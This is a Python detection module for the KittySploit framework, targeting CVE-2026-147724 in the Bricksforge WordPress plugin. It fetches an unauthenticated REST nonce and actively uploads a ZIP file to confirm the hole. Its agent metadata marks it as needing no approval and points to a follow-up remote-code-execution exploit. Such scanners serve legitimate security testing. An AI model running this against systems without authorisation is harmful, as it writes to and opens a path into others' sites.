#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-147724 — Bricksforge <= 4.1.0 ZIP model extraction + Pro Forms upload."""

import secrets

from kittysploit import *
from lib.protocols.http.http_client import Http_client
from lib.protocols.http.wordpress import Wordpress
from lib.protocols.http.bricksforge import Bricksforge_pro_forms


class Module(Scanner, Http_client, Wordpress, Bricksforge_pro_forms):
    CVE_ID = "CVE-2026-147724"
    _PLUGIN = "bricksforge"
    _VULN_HIGH = (4, 1, 0)

    __info__ = {
        "name": "Bricksforge ZIP model upload detect (CVE-2026-147724)",
        "description": (
            "Detects Bricksforge <= 4.1.0: nopriv REST nonce, unauthenticated "
            "form_file_upload accepting application/zip (3D model ZIP chain)."
        ),
        "author": ["KittySploit Team", "im0xfay"],
        "severity": "critical",
        "cve": [CVE_ID],
        "references": [
            "https://nvd.nist.gov/vuln/detail/CVE-2026-147724",
            "https://github.com/im0xfay/CVE-2026-147724",
            "https://pocindex.io/CVE-2026-147724",
        ],
        "tags": ["wordpress", "bricksforge", "file-upload", "zip", "cve-2026-147724"],
        "agent": {
            "risk": "active",
            "effects": ["network_probe"],
            "expected_requests": 3,
            "approval_required": False,
            "produces": ["tech_hints", "risk_signals", "exploit_paths"],
            "chain": {
                "suggested_followups": [
                    "exploits/multi/http/bricksforge_cve_2026_147724_upload_rce",
                ],
            },
        },
    }

    base_path = OptString("/", "WordPress base path", False)

    def run(self):
        base = self.wp_normalize_base_path(self.base_path or "/")
        version = self.wp_plugin_version(self._PLUGIN, base) or ""
        if version and not self.wp_version_in_range(version, (0, 0, 0), self._VULN_HIGH):
            return False

        nonce = self.bricksforge_regenerate_nonce(base)
        if not nonce:
            return False

        zip_name = f"model-{secrets.token_hex(3)}.zip"
        zip_bytes = self.build_zip_model_archive()
        resp, _ = self.bricksforge_upload_multipart(
            nonce=nonce,
            filename=zip_name,
            content_type="application/zip",
            body=zip_bytes,
            base_path=base,
        )
        if not resp:
            return False
        status = int(resp.status_code or 0)
        text = resp.text or ""
        if status in (200, 201) and (".zip" in text.lower() or "file" in text):
            detail = f"REST accepted ZIP upload (plugin {version or '?'})"
            self.set_info(severity="critical", cve=self.CVE_ID, reason=detail, confidence="high")
            return True
        return False